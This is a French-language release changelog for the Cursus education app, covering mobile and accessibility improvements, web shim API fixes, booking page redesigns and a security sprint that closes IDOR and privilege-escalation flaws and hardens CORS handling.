- Lumen (3) : createLumenChapterFile, updateLumenChapterFile, downloadLumenNotesExport (adapte web : telecharge JSON au lieu de ZIP local)

**Ajoute (10 natives Electron, no-op explicites)** :

setTheme, clearAuth, openLogsFolder, offlineRead, offlineClear,
updaterQuitAndInstall, getUpdaterRemoteConfig, setUpdaterBetaOptIn,
onUpdaterError, onUpdaterProgress. Retournent { ok: true } neutres
ou unsubscribe no-op au lieu de tomber dans le Proxy fallback.

**Restent (9, scope live/realtime non bloquant pilote)** :

- emitLiveCodeUpdate (socket emit live code prof)
- onLiveBoardUpdate, onLiveCodeUpdate, onLiveConfusionUpdate,
  onLiveSelfPacedUpdate, onPollUpdate, onStatusChange (socket listeners
  live + status presence)
- onRuntimeError (Electron-only, deja dans SILENT_FALLBACKS)
- offlineWrite (Electron-only)

Ces 9 manques degradent la fonctionnalite Live en mode web (les
participants verraient les changements seulement apres refresh), mais
les sessions live se font en presentiel desktop pour le pilote CESI.
A cabler dans une release dediee si besoin.

**Outils audit** : `comm -23 preload-keys shim-keys` permet de
detecter rapidement les nouveaux trous a chaque release.
Idealement ajouter un test d'integration qui valide
que toutes les cles preload existent dans le shim.

## v2.332.0 (2026-05-11)

### Mobile : login/signup fluide + APIs agenda/booking manquantes en web shim

**1. Login/Signup mobile : refonte single-column fluide**

Avant : layout 2 colonnes desktop applique tel quel sur mobile. Panneau
brand 42% gaspille l'espace, `.auth-row-2` (prenom+nom, promo+password)
restait en grid 2 colonnes sur ecran etroit (champs ecrases), inputs en
14px declenchaient le zoom iOS au focus.

Maintenant en `<= 768px` :

- **Single column** : `auth-shell` passe en `flex-direction: column`,
  brand devient bandeau compact en haut (logo + nom seulement, tagline
  + feature-list masques).
- **Champs empiles** : `.auth-row-2` -> 1 colonne.
- **Inputs 16px** : pas de zoom iOS au focus. Padding 12-14, min-height 46.
- **Touch targets 44-48px** : submit, secondary, password toggle, back.
- **Safe-area-inset top/bottom** : padding adapte au notch.
- **Actions stack** : retour + submit empiles verticalement (submit
  en premier visuellement via `column-reverse`).
- **Petit mobile (≤ 380px)** : padding encore reduit, logo 36px.
- **`touch-action: manipulation`** sur tous les elements interactifs
  (no double-tap zoom delay).

**2. Bug agenda mobile : `getPromoCalendarEvents` absent du web shim**

Symptome : sur mobile/web, l'agenda n'affichait jamais les events des
calendriers de promo (cours via abonnements ICS Outlook/Google publics).

Root cause : `src/web/api-shim.ts` n'exposait PAS `getPromoCalendarEvents`
(ni les autres routes calendar-subscriptions ni les routes booking).
Le store agenda fetche en `Promise.all` avec `silent: true` -> l'erreur
est avalee, `externalEvents` reste vide, aucun event affiche.

Ajout au web shim :

- `getPromoCalendarEvents`, `list/create/update/delete/refreshPromoCalendarSubscription`
- `getOutlookEvents` (sync Microsoft Graph cote prof)
- `getCalendarFeedUrl` (l'URL iCal pour souscrire externalement)
- `getReminders` / `createReminder` / `updateReminder` / `deleteReminder`
  (rappels enseignant dans l'agenda)
- `updateTravail` / `updateTravailScheduled` (drag-to-reschedule
  deadline depuis l'agenda)
- **Tout le bloc booking** : `getBookingEventTypes`,
  `getBookingAvailability`, `setBookingAvailability`, `getMyBookings`,
  campagnes, OAuth Microsoft, etc. Sans ces routes la page RDV etait
  egalement cassee en mode mobile/PWA.

C'est l'explication de pourquoi plein de features marchaient en
Electron desktop mais pas en mobile/PWA : le web shim avait pris du
retard sur le preload Electron. Audit complet shim/preload a faire
pour eclaircir les autres trous (ex : potentiellement Outlook
events, signature, lumen).

## v2.331.3 (2026-05-11)

### CORS multi-origines + default safe

Suite a l'incident 502 pilote du 11 mai (CORS_ORIGIN=* dans .env du VPS
declenchait fail-fast v2.331.0, container en restart loop, webhook
injoignable). v2.331.2 a leve le fail-fast. v2.331.3 ameliore le
parsing :

- **Multi-domaines** : `CORS_ORIGIN=https://app.cursus.school,https://cursus.school`
  fonctionne maintenant (split + tableau passe a cors npm).
- **Wildcard `*`** : accepte (avec log.error bruyant pour rappeler la
  faille) au lieu de crasher.
- **Default safe** : si `CORS_ORIGIN` absent en prod, on passe `null`
  a cors() = fail-closed (refuse tout). Avant : fallback localhost,
  qui en prod etait une faille (XSS tierce -> requetes credentialed).
- **Aide a la decouverte** : la fonction `parseCorsOrigin` est typee
  pour permettre une migration future vers une regex ou liste de
  patterns sans casser le contrat.

## v2.331.2 (2026-05-10)

### Hotfix prod 502 : revert CORS_ORIGIN fail-fast

La v2.331 introduisait un `process.exit(1)` si `CORS_ORIGIN` etait
absent ou wildcard en non-development (audit H-5). Probleme : les
deploiements existants dont le `.env` n'avait pas CORS_ORIGIN
defini ont vu le serveur entrer en crash loop -> 502 cote reverse
proxy -> coupure totale du pilote.

Compromis : on garde le fail-fast strict pour `JWT_SECRET` (vraie
faille : tokens forgeables) mais on passe a un `log.error` bruyant
sans exit pour `CORS_ORIGIN` manquant ou wildcard. L'admin doit
corriger au plus tot, mais le service reste up.

Comportement :
- JWT_SECRET absent ou < 32 chars en non-dev -> exit 1 (inchange)
- CORS_ORIGIN absent en non-dev -> log error + fallback localhost
- CORS_ORIGIN=* en non-dev -> log error + warning

Le serveur log clairement quel parametre manque pour faciliter le
diagnostic via les logs centralisees.

## v2.331.1 (2026-05-10)

### Hotfix tests : alignement sur les nouvelles regles d'authorization

Les tests `teachers-routes.test.js` et `promotions-isolation.test.js`
encodaient l'ancien comportement (vulnerable) :
- teacher pouvait creer des intervenants TA -> maintenant admin only
- teacher pouvait creer/modifier toute promo -> maintenant admin pour
  POST, requirePromoAdmin (membre de teacher_promos) pour PATCH

Tests mis a jour pour utiliser `adminToken` la ou requireRole('admin')
est exige, et seedant `teacher_promos (1, 1)` pour que le PATCH par le
prof passe sur sa propre promo. Ajout de tests anti-regression :
- `teacher CANNOT create an intervenant (403)`
- `prof ne peut PLUS creer une promo (403)`
- `prof NON-responsable d'une autre promo ne peut pas la modifier (403)`

110 fichiers, 1755 tests, tous OK.

## v2.331.0 (2026-05-10)

### Sprint 1 securite : 7 fixes pre-pilote + bouton suppression compte RGPD

Suite a l'audit backend du 10 mai. Tous les criticals + highs identifies
qui menacent l'isolation cross-promo et le pilote CESI sept 2026 sont
desormais bloques cote serveur.

**CR-1 (CRITICAL) — IDOR cluster promotions + canaux** :
N'importe quel teacher pouvait avant `PATCH /api/promotions/:id` (renommer
une autre promo), `DELETE /channels/:id` (supprimer un canal cross-promo),
`POST /channels/members` (ajouter/retirer des etudiants), categories
rename, etc. Maintenant tous ces endpoints exigent `requirePromoAdmin`
(verifie `teacher_promos`). Ajout des helpers `promoFromChannelIdParam`,
`promoFromIdParam`, `promoFromBody`, `promoFromBodyChannel`.

**CR-2 (CRITICAL) — Assignments cross-promo** :
`POST /api/assignments` accept ait `req.body.channelId` sans verifier
l'ownership. Maintenant : `requirePromoAdmin(promoFromBodyChannel)`.
Idem pour `/schedule` et `/group-member` (ajout `requireTravailOwner`).

**H-1 (HIGH) — /uploads scope check** :
Avant : tout JWT valide pouvait fetcher tout fichier `/uploads/<X>`.
Maintenant : nouvelle table `uploads(filename, owner_id, owner_type, kind,
channel_id, dm_peer_id, travail_id, ...)` (migration v92) + middleware
`canAccessUpload` qui verifie owner OR scope (canal, DM, devoir).
`POST /api/files/upload` accepte `kind` + `channelId/dmPeerId/travailId`
en form-data pour tracker. Fallback legacy "JWT only" pour les fichiers
existants sans row (transition douce).

**H-2 (HIGH) — Privilege escalation TA** :
`POST /api/teachers` passe de `requireRole('teacher')` a
`requireRole('admin')`. Avant : tout teacher pouvait creer arbitrairement
des comptes TA et leur affecter des projets/promos.

**H-3 (HIGH) — Photo write ownership** :
- Photo etudiant : ownership check pour students (lui-meme uniquement),
  `requirePromoAdmin` pour teachers, admin bypass.
- Photo teacher : `req.user.id === target` (sauf admin). Avant : tout
  teacher pouvait ecraser la photo de tout user (XSS-reflechi via SVG
  dataURI possible).

**H-4 (HIGH) — find-user enumeration cross-promo** :
`GET /api/auth/find-user?name=X` filtre maintenant pour les students :
ne retourne un autre student que s'il est dans la meme promo. Teachers
restent visibles (DMs cross-promo). Avant : enumeration possible du
directory complet de l'ecole.

**H-5 (HIGH) — CORS_ORIGIN fail-fast** :
En non-development (production / staging / preprod), refuse de demarrer
si `CORS_ORIGIN` absent ou `*`. Avant : warning + fallback localhost,
qui passait a la trappe en cas de NODE_ENV mal positionne.

### Bonus : Parametres > Suppression de compte (RGPD Art. 17)

Section "Session" en bas de "Mon compte" avec :
- Bouton **Se deconnecter** (etait deja dans la sidebar du modal mais
  pas visible sur tabs mobile).
- Bouton **Supprimer mon compte** (etudiants uniquement). Modale de
  confirmation avec saisie du mot de passe + texte 'SUPPRIMER' a
  taper exactement.

Cote serveur : `DELETE /api/auth/account` anonymise au lieu de hard
delete : nom devient "Compte supprime #<id>", email/photo/password
effaces, `deleted_at` set. Preserve l'integrite pedagogique (FK
depots/notes/audit_log) tout en respectant le droit a l'oubli.
Migration v93 ajoute `students.deleted_at`.

Tests d'integration cross-promo + ownership : reportes dans une
release dediee (v2.332).

## v2.330.0 (2026-05-10)

### Mobile : acces aux Parametres dans la sheet "Plus"

Avant : sur mobile, le bouton avatar (qui ouvre SettingsModal sur
desktop via NavRail) n'existait pas — l'utilisateur n'avait aucun
acces aux parametres : theme, taille de police, densite,
deconnexion, RGPD, changement de mot de passe, etc.

Maintenant : item "Parametres" en bas de la sheet "Plus", au-dessous
des apps secondaires. Tap -> ferme la sheet + ouvre `SettingsModal`
en plein ecran (qui est deja responsive grace au @media max-width
768px de la modale).

Action item (pas une route), donc pas de routeName ni de variant
particulier — juste l'icone Settings + label.

## v2.329.0 (2026-05-10)

### Fix : doublon boutons fenetre Windows + alignement overlay

La v2.328 avait introduit des boutons custom reduire/agrandir/fermer
dans la titlebar Vue. Probleme : Electron utilise deja
`titleBarOverlay` (cf. main/index.ts) qui affiche les VRAIS boutons
natifs Windows en haut a droite. Resultat : doublon visible — les
boutons natifs Windows a droite + mes boutons custom au centre.

Decision : retirer les boutons custom. Les natifs gerent eux-memes
hover Mica/Acrylic, snap layouts, preview au survol, animations,
window inactive — toute reimplementation custom donne au mieux 80%
de l'experience native.

**Changements** :

- `TitleBar.vue` : retrait des 3 boutons custom. La barre devient
  juste une zone draggable + le gradient de fond qui prolonge les
  colonnes du dessous (rail / sidebar / main).
- `titleBarOverlay.height` : 36px -> 32px. Aligne sur
  `--titlebar-height` CSS. Avant, les boutons natifs depassaient de
  4px sous la zone draggable.
- `THEME_COLORS.titlebar` : matche desormais `--bg-main` (zone droite
  ou sont places les boutons), au lieu de `--bg-rail` (gauche). Sur
  themes dark/night/marine, plus de bande sombre dissociee derriere
  les boutons natifs.

## v2.328.0 (2026-05-10)

### TitleBar : boutons fenetre Windows alignes Fluent UI

Les boutons reduire / agrandir / fermer utilisaient des icones lucide
(stroke-width 2.5) qui rendaient flou a 10px et les proportions
n'etaient pas alignees sur Win11 natif. Resultat : les boutons
ressemblaient a "des boutons custom d'une app Electron", pas a des
controles natifs Windows.

**Changements** :

- **Icones SVG inline** dessinees a la main avec `stroke-width: 1` et
  `shape-rendering: crispEdges` / `geometricPrecision`. Rendu
  pixel-perfect a 10x10. Geometrie copiee des Segoe Fluent Icons :
  - Reduire : trait horizontal centre (E921)
  - Agrandir : carre simple (E922)
  - Restaurer : deux carres superposes (E923)
  - Fermer : X (E8BB)
- **Hover instantane** (suppression de la transition 200ms) — Win11
  natif n'a pas de fade au hover.
- **Etat fenetre inactive** : `window.addEventListener('blur'/'focus')`
  detecte la perte de focus, les boutons passent a `opacity: .65`
  comme les autres apps Windows quand elles ne sont pas au premier
  plan. Restoration au hover pour la clarte UX.
- **Hover min/max** : `rgba(255,255,255,.08)` (matche l'effet
  Mica/Acrylic Win11) au lieu de `--bg-elevated` (qui rendait un fond
  mal contraste sur certains themes).
- **Hover close** : conserve #C42B1C (rouge Fluent), ajoute un etat
  pressed a #B32613 (Win11 a deux variantes hover/press).
- **Focus ring** : 1px aligne sur la bordure interne (norme Win11),
  au lieu de 2px outset.
- **Themes clairs** : adaptations parallele pour light / sepia /
  cursus (couleurs plus contrastees, hover noir 6%).

## v2.327.0 (2026-05-10)

### Mobile a11y : sidebar drawer focus trap + MessageInput IME hints

**1. Sidebar drawer mobile : focus trap + role=dialog**

Quand le drawer s'ouvre (tap hamburger ou swipe), il devient une
vraie modale plein ecran sur mobile. Auparavant, Tab faisait
fuir le focus vers le contenu derriere le backdrop (chat, devoirs,
etc.). Maintenant : `useFocusTrap` cycle Tab/Shift+Tab dans la
sidebar, le focus initial revient au premier element focusable, et
le focus precedent est restaure a la fermeture. Le drawer prend
aussi `role="dialog"`, `aria-modal="true"`, `aria-label="Menu
lateral"`, et `Escape` le ferme. Sur desktop : `sidebarOpen` reste
toujours `false`, donc le trap ne s'active jamais (zero impact
desktop).

**2. MessageInput : enterkeyhint + autocapitalize + spellcheck**

Sur mobile, le clavier affichait par defaut "Entree" comme touche
d'action. `enterkeyhint="send"` la transforme en "Envoyer" sur les
claviers qui le supportent (Gboard, SwiftKey, iOS QuickType).
N'affecte pas le comportement (Enter fait toujours saut de ligne,
Cmd+Enter envoie selon prefs) — seulement l'icone du clavier.
`autocapitalize="sentences"` met une majuscule auto en debut de
phrase (UX standard chat). `spellcheck="true"` explicite.

## v2.326.0 (2026-05-10)

### Mobile : keyboard handling, a11y, skeleton chargement

**1. `useMobileKeyboard()` composable + CSS keyboard-aware**

Probleme : sur Chrome Android, quand l'etudiant tape sur le champ de
saisie d'un message, le clavier mobile s'ouvre mais la barre
`.message-input-area` reste a `bottom: 0` du viewport layout
(qui n'a pas bouge), donc elle se retrouve cachee derriere le clavier.
iOS Safari resize automatiquement, mais pas Chrome Android.

Solution : le composable lit `window.visualViewport.height`,
calcule la hauteur du clavier et expose `--mobile-kb-h` sur `<html>`
+ classe `.has-mobile-keyboard`. Le CSS translate la barre de saisie
vers le haut et masque la `MobileNav` (qui de toute facon est
inutilisable clavier ouvert et masque la zone de saisie).

**2. BottomSheet : focus trap (a11y)**

Le `useFocusTrap` existant (deja utilise par Modal/ConfirmModal) est
maintenant appele sur la sheet quand elle est ouverte. Tab et
Shift+Tab cyclent dans la sheet, le focus initial revient au premier
element focusable, le focus precedent est restaure a la fermeture.
Critique pour les utilisateurs au clavier / lecteur d'ecran qui
sinon perdaient leur focus dans le contenu derriere.

**3. Aria-live sur badges Live et Notifications**

Sur le bouton "Plus" de MobileNav, la pastille rouge "Live en cours"
et le compteur de notifications non lues etaient muets pour les
lecteurs d'ecran. Maintenant `role="status"` + `aria-live="polite"` :
le SR annonce automatiquement "Session Live en cours" quand une
session demarre, et "X notifications non lues" quand le compteur
change. Idem dans MobileAppsSheet pour le badge "En cours" Live.

**4. PWA install : meta tags supplementaires**

`apple-mobile-web-app-title="Cursus"` (nom court a l'ecran d'accueil
iOS), `mobile-web-app-capable="yes"` (Android non-Chrome),
`application-name="Cursus"` (Windows tile, autres OS).

**5. MessagesMobileList : skeleton de chargement**

Avant : flash empty -> liste qui apparaissait au mount d'un user
lent. Maintenant : 5 lignes pulsantes (avatar + 2 lignes de texte)
visibles tant que `loading.value === true` et que la liste est vide.
Anim respecte `prefers-reduced-motion`.

### Touch targets supplementaires
`.btn-icon` etait passe a 44x44 sur mobile en v2.325 mais le commentaire
faisait reference a la mauvaise version. Documentation corrigee.

## v2.325.0 (2026-05-10)

### Mobile : install PWA + perf MessagesMobileList + cache sidebar

**1. Bandeau d'installation PWA (`PwaInstallBanner.vue`)**

Avant : sur mobile web, aucun signal que Cursus est installable. Sur
Chrome Android le menu "Installer l'application" est cache dans le
menu trois-points. Sur iOS Safari il faut connaitre le geste
"Partager > Sur l'ecran d'accueil" — la majorite des etudiants ne
le decouvrira jamais. Maintenant : un bandeau visible en bas de
page mobile :

- Android/Chrome : ecoute `beforeinstallprompt`, bouton "Installer"
  declenche le prompt natif.
- iOS Safari : detection UA + bandeau "Comment ?" qui ouvre une
  modale avec les 3 etapes Partager > Sur l'ecran d'accueil >
  Ajouter, illustrees avec leurs icones.
- Persistance : si l'utilisateur dismiss, on ne re-affiche pas
  pendant 30 jours. Si l'app est deja en `display-mode: standalone`,
  jamais affiche.

**2. MessagesMobileList : O(N×M) -> O(1) via Sets/Maps**

Avant : pour chaque ligne DM rendue, `appStore.isUserOnline(name)`
faisait un `.some()` sur `onlineUsers` (O(M)) et `getDmPreview()` un
`.find()` sur `recentDmContacts`. Avec 30 utilisateurs en ligne et
50 DMs, ca faisait 1500 comparaisons string par re-render.

Maintenant : `onlineUserNames` (Set) et `dmPreviewByName` (Map) sont
des computed construits une fois, lookups en O(1) dans le template.

**3. `useSidebarData.load()` deduplique via TTL 30s**

Avant : a chaque mount de `MessagesMobileList` (l'utilisateur entre
puis sort d'une conversation), `load()` declenchait getPromotions +
getStudents + getChannels + getRecentDms — meme si les donnees
etaient fraiches. Maintenant : un timestamp par scope (staff /
student) court-circuite les fetch dans les 30s. Force-reload via
`load(true)` ou `invalidateLoadCache()` apres impersonation /
changement de promo.

Bonus : `loadTeacherSidebar` parallelise maintenant
`loadTeacherChannels()` et `loadRecentDmContacts()` au lieu de les
sequentialiser.

**4. Touch targets `.btn-icon` : 40x40 -> 44x44 sur mobile**

WCAG 2.2 recommande 44x44 (AAA) pour les actions tactiles. Sur les
en-tetes channel-header / page-header / agenda-toolbar, les boutons
icone (recherche, filtres, fichiers, members) etaient a 40x40, juste
sous le seuil. Idem `modal-close`. Reactions restent a 40x40 (densite
voulue).

**Skip** apres analyse :
- Compteur de notifs unread incremental dans le store : la version
  computed actuelle est deja memoizee par Vue/Pinia, le filter ne
  re-run que sur mutation de `notificationHistory`. Pas de perf
  reelle a gagner sous N=100.
- Race `setLoadRecentDmContacts` : faux positif de la review. Chaque
  appel a `useSidebarData()` cree un closure isole, pas de partage
  d'etat entre Sidebar et MessagesMobileList.

## v2.324.0 (2026-05-10)

### Refactoring : 6 dettes techniques liquidees apres l'audit mobile

Suite au /simplify de la v2.323.0 qui avait identifie 6 chantiers de
dette technique reportes "pour scope". Aucun changement de comportement
visible utilisateur, uniquement de la propre.

**1. `closeActiveConversation()` dans `appStore`**
Avant : 4 sites (MessagesView, useSidebarNav, useSidebarActions x2)
faisaient leur propre sequence d'assignations directes sur
`activeChannelId` / `activeDmStudentId` / `activeChannelName`.
Risque : oublier un champ dans une suppression de canal et laisser
le header afficher l'ancien nom. Maintenant : une action centralisee
qui reset aussi `activeDmPeerId`, `activeChannelDescription`,
`activeChannelIsPrivate`, `activeChannelMemberCount`,
`activeChannelArchived`. Sites migres.

**2. `useUnreadCounts()` composable partage**
Avant : NavRail, MobileNav, MobileAppsSheet, App.vue calculaient chacun
leur `Object.values(...).reduce(...)` sur `unread`/`unreadDms`/
`mentionChannels` et leur `notificationHistory.filter(!read)` — 4
implementations divergentes (taskbar incluait grade/deadline, l'autre
non...). Risque que le badge Windows differe du badge UI sur la meme
machine. Maintenant : un composable expose `channelUnread`,
`channelMentions`, `dmUnread`, `messagesBadge`, `notificationsUnread`,
`taskbarBadge` (tous des `ComputedRef<number>`).

**3. Routes nommees**
`router.push('/agenda')` -> `router.push({ name: 'agenda' })` partout
ou les paths etaient en dur (MobileNav, MobileAppsSheet). Si un path
change, les noms restent.

**4. `useUiStore` + suppression du prop drilling toggleSidebar**
Avant : `App.vue` declarait `sidebarOpen` + `toggleSidebar` et les
poussait via `:toggle-sidebar="toggleSidebar"` a 14 vues (Admin,
Bookmarks, Dashboard, Devoirs, Documents, Files, Lumen, Messages,
Agenda, Booking, Games, TabBooking, DashboardTeacher, DashboardStudent,
TeacherHeader, DevoirsHeader). Chaque vue redeclarait la prop puis la
transmettait a `MobileMenuButton`. Maintenant : un store Pinia
`useUiStore` expose `sidebarOpen`, `sidebarCollapsed`, `toggleSidebar`,
`closeSidebar`, `openSidebar`, `toggleSidebarCollapsed`. Aucune prop a
threader. `MobileMenuButton` lit le store directement.

**5. `useNavItems()` composable partage**
Avant : `NavRail` et `MobileAppsSheet` declaraient chacun leur liste
d'items (Dashboard, Messages, Devoirs, Lumen, Documents, Fichiers,
Agenda, Booking, Live, Jeux, Admin) avec des regles `isVisible()`
quasi-identiques mais reecrites a la main. Risque que l'un evolue sans
l'autre. Maintenant : la liste maitre est dans `composables/useNavItems.ts`,
chaque consommateur la filtre selon son besoin (`MOBILE_BAR_IDS`
exporte aussi pour eviter les doublons entre MobileNav et la sheet).

**6. `BottomSheet` primitive (`components/ui/BottomSheet.vue`)**
Pattern iOS/Android non trivial : slide-in, backdrop, swipe-down,
escape, body-scroll-lock avec save/restore, force-close sur changement
de route, Teleport. Etait inline dans MobileAppsSheet. Extrait pour
permettre la reutilisation (futures sheets : filtres mobile sur Devoirs
/ Documents, picker de date mobile, etc.).

**Bonus** : nettoyage des imports `Menu` orphelins dans 6 fichiers
(remplaces par `MobileMenuButton`), suppression de classes CSS mortes
(`adm-menu-btn`, `bm-menu-btn`, `mobile-hamburger` quand le bouton
inline a disparu).

## v2.323.0 (2026-05-07)

### Refonte mobile : barre Plus + liste conversations + hamburger universel

**Pourquoi** : audit mobile sur la version pilote a revele 4 trous bloquants
qui empechaient un usage fluide depuis un smartphone.

1. **Choix du correspondant impossible sur Messages** : sur `/messages` sans
   canal actif, l'empty state demandait de "selectionner un salon dans la
   barre laterale" mais aucune barre n'etait visible et le hamburger
   n'apparaissait que si un canal etait deja choisi. Catch-22.

2. **Apps secondaires inaccessibles** : MobileNav listait 5 destinations en
   dur (Accueil/Messages/Devoirs/Cours/Live). Documents, Calendrier, RDV,
   Fichiers, Signets, Jeux, Admin etaient invisibles sur mobile. Aucun
   equivalent du "Plus" desktop.

3. **Hamburger absent sur 5 vues** : Agenda, Booking (prof), Files, Lumen
   ne disposaient pas du bouton menu en mobile. Acces sidebar uniquement
   via swipe (non decouvrable).

4. **Notifications inaccessibles** : la cloche n'existait que dans NavRail
   desktop. Sur mobile, l'historique des notifs etait entierement invisible.

### Changements

**Barre du bas (5 emplacements fixes)** :
`Accueil  ·  Messages  ·  Devoirs  ·  Agenda  ·  Plus`

Cours descend en haut de la sheet Plus. Live aussi (l'invitation Live
arrive deja en pop-up plein ecran via `live-invite-popup`, donc pas de
regression urgence). Le bouton Plus porte une pastille rouge pulsante
quand une session live est en cours pour l'etudiant, ou un compteur bleu
si des notifications sont non lues.

**Bottom sheet "Plus"** (`MobileAppsSheet.vue`) :

- Slide-in depuis le bas, swipe-down pour fermer, tap sur backdrop OK,
  Escape OK. Bloque le scroll de la page derriere quand ouverte.
- Grille 3 colonnes : Notifications (badge unread), Live (badge "En
  cours"), Cours, RDV (prof), Documents (staff), Fichiers (prof),
  Signets, Jeux, Administration. Filtre par role / module.
- Tap sur Notifications ouvre le `NotificationPanel` en plein ecran
  mobile (overlay au-dessus de la sheet).

**MessagesView mobile : liste de conversations plein ecran** :

- `MessagesMobileList.vue` remplace l'empty state sur `/messages` quand
  aucun canal/DM n'est actif et viewport <= 768px.
- Affiche : recherche unifiee, salons groupes par categorie (avec
  unread/mention), DMs recents (avec preview, en ligne, unread).
- Tap sur un salon/DM ouvre la conversation. Bouton retour `<` dans le
  header revient a la liste sans repasser par la sidebar.
- Reutilise `useSidebarData`, `useSidebarDm`, `useSidebarNav` : zero
  duplication de business logic.

**Hamburger universel** :

- Composant `MobileMenuButton.vue` (40x40 hit area, visible uniquement
  <= 768px) injecte dans Agenda, Booking (TabBooking), Files, Lumen.
- Permet d'ouvrir le drawer sidebar global pour acceder aux contextes
  metier (mini-cal Agenda, repos Lumen, etc.) sans dependre du swipe.

**Hardening mobile global (layout.css)** :

- `touch-action: manipulation` sur tous les elements interactifs en
  <= 768px (supprime la latence 300ms du double-tap zoom).
- `overscroll-behavior-y: contain` sur `.main-wrapper` (bloque le
  rebond pull-to-refresh natif intempestif sur Chrome/Safari).
- `padding-top: env(safe-area-inset-top)` sur les en-tetes de page
  (channel-header, page-header, agenda-toolbar, ui-page-header,
  fv-header) pour gerer le notch en mode standalone PWA.

**Fichiers** :

- `src/renderer/src/components/layout/MobileAppsSheet.vue` (nouveau)
- `src/renderer/src/components/layout/MobileMenuButton.vue` (nouveau)
- `src/renderer/src/components/chat/MessagesMobileList.vue` (nouveau)
- `MobileNav.vue`, `MessagesView.vue`, `AgendaView.vue`, `BookingView.vue`,
  `FilesView.vue`, `LumenView.vue`, `TabBooking.vue`, `layout.css` (modifies)

## v2.316.0 (2026-05-06)

### Fix : "Lien introuvable" sur invitations campagne + filtre erreur tooltipContainer

**Cas remonte par le pilote** : `https://app.cursus.school/#/book/c/TOKEN`
affichait "Lien introuvable" pour une invitation pourtant valide. Cause :
la query `getCampaignByInviteToken` faisait des `INNER JOIN students` et
`JOIN users`, donc si l'etudiant ou le prof avait ete supprime entre
l'envoi de l'invitation et le clic, la query renvoyait null comme si
l'invite n'existait pas. Or `booking_campaign_invites.student_id` n'a
pas de FK CASCADE — les FK orphelines sont possibles.

Server fixes :

- `getCampaignByInviteToken` : passe en `LEFT JOIN students/users`. Une
  invite avec FK orpheline n'est plus traitee comme inexistante.
- `loadInviteContext` (campaignPublic.js) : fallback texte "Etudiant
  invite" / "Enseignant" si les noms sont null. Affiche le 404 reel
  uniquement si l'invite n'existe pas en DB.
- Log diagnostic `[campaign-public] not_found` avec prefixe du token
  (8 chars) + IP pour traquer les futurs cas.

**Filtre erreur "tooltipContainer does not exist"** : cette erreur
benigne (vendor minifie non localise, cf. v2.255.0 qui n'avait pas pu
la traquer) generait un toast intempestif sur les pages publiques de
booking. Ajout d'un filtre `isBenignError()` dans `errorReporter.ts` :

- Ne genere plus de toast utilisateur ni de report serveur pour les
  erreurs match `BENIGN_ERROR_PATTERNS`.
- Toujours log en console pour diagnostic.
- Couvre aussi les ResizeObserver loop (autre bruit navigateur).
- 21 tests passent (5 nouveaux pour `isBenignError`).

## v2.315.0 (2026-05-06)

### Page RDV : sidebar simplifiee + modal de detail au clic sur le calendrier

Suite a la refonte v2.314 : la sidebar restait redondante (stats deja
visibles dans la stats-strip de la page principale, "Configuration
depliable" qui dupliquait les tabs). En meme temps, manque ergo : on
voyait un RDV dans le calendrier mais on ne pouvait pas cliquer dessus
pour avoir le detail.

**SidebarBooking.vue**

- Retire le bandeau de 3 stats (cette semaine / en attente / campagnes)
  : redondant avec la stats-strip de la page principale qui les expose
  deja en chips cliquables.
- Retire le panneau "Configuration depliable" : les tabs de la page
  principale (Types / Campagnes / Disponibilites) sont l'endroit
  canonique. Le bouton "Nouveau type" est en haut de la page.
- Plus de routes ni d'event custom 'cursus:booking-create-type' ni de
  composable useCampaigns dans la sidebar.
- Sidebar reduite a : header, CTA "Nouveau RDV", chips services, liste
  des prochains RDV. Plus court d'environ 200 px.

**BookingCalendarView.vue**

- Bloc evenement maintenant cliquable. Emit booking-click au clic ou
  Enter/Space. Curseur pointer, hover lift + shadow, focus-visible
  outline blanc.
- Hauteur du bloc strictement proportionnelle a la duree (suppression
  du min-height de 2 % qui ecrasait les RDV courts). Un RDV de 30 min
  fait visuellement la moitie d'un de 60 min.
- aria-label complet pour lecture d'ecran.

**BookingDetailModal.vue (nouveau)**

- Modal lecture seule. Affiche : type avec dot couleur, statut badge,
  date longue, plage horaire + duree, etudiant, tuteur entreprise,
  lien visio.
- Actions : Fermer + "Rejoindre la visio" (lien direct si visio_url).
- Pas d'edition pour l'instant (pas d'endpoint d'annulation cote
  prof : seulement via le lien email d'invitation).

**TabBookingMyBookings.vue**

- Cards de la liste deviennent des boutons cliquables (au lieu de div
  passifs). Cohrence avec le calendrier : clic n'importe ou ouvre le
  detail.
- Cable l'event booking-click du calendrier vers openDetail() qui
  ouvre BookingDetailModal pre-rempli.

## v2.314.0 (2026-05-06)

### Refonte page RDV : sobriete, suppression des redondances, lisibilite

Audit honnete de la page Rendez-vous : 11 KPI sur la meme page (sidebar
+ header + CampaignManager), triple representation du "Prochain RDV",
double pill Microsoft, CampaignManager force en bandeau permanent
au-dessus du contenu utile. Resultat : ~250 px de hauteur avant le
contenu utile, page bruyante.

**Changements TabBooking.vue (page principale)**

- Pill Microsoft du header supprimee : la sidebar la contient deja.
- Callout "Prochain RDV < 24h" supprime : doublon avec la liste des
  prochains RDV deja affichee dans la sidebar.
- Stats strip refondue : 4 cards verticales 22 px -> 4 chips
  horizontaux compacts qui filtrent l'onglet correspondant. Hauteur
  divisee, continuum visuel avec les pills tabs.
- CampaignManager passe en 4eme tab (au lieu d'un bandeau permanent
  au-dessus). Les visites tripartites sont une feature ponctuelle.
- Nouvel ordre des tabs : Mes RDV (default) / Types / Campagnes /
  Disponibilites.

**TabBookingMyBookings.vue**

- Border-left dynamique : utilise `event_type.color` au lieu de
  `var(--color-rex)` fige. Coherent avec sidebar + grille calendrier.
- Header `col-header` redondant avec le label de la tab supprime ->
  toolbar discret avec compteur + toggle vue + CTA.

**TabBookingEventTypes.vue / TabBookingAvailability.vue**

- Headers internes (icone + titre identique a la tab parent) supprimes
  au profit d'un toolbar/sous-titre discret. Reduction de 30 px par
  composant.

**CampaignManager.vue**

- Header h2 + sous-titre + 4 KPI bandeau (drafts/active/closed/
  reservations) -> simple sous-titre informatif inline avec ratio
  "X/Y RDV reserves (Z %)" + CTA. ~70 lignes de CSS retirees.

**SidebarBooking.vue**

- CTA hint "creer pour 1+ etudiants" supprime (redondant avec le
  bouton "Nouveau RDV" qui ouvre la modale evidente).
- Services chips MS+SMTP : si tout est OK on consolide en 1 chip
  discrete "Services connectes". Si un service est en panne ou
  warning, on detaille comme avant. Reduit le bruit visuel en regime
  normal (90 % du temps tout est vert).

**Bilan**

- ~250-300 px de hauteur en moins avant le contenu utile.
- Plus de doublon d'info entre sidebar et page.
- Couleurs coherentes entre sidebar / liste RDV / grille calendrier.
- Build OK, 56 tests booking passent.

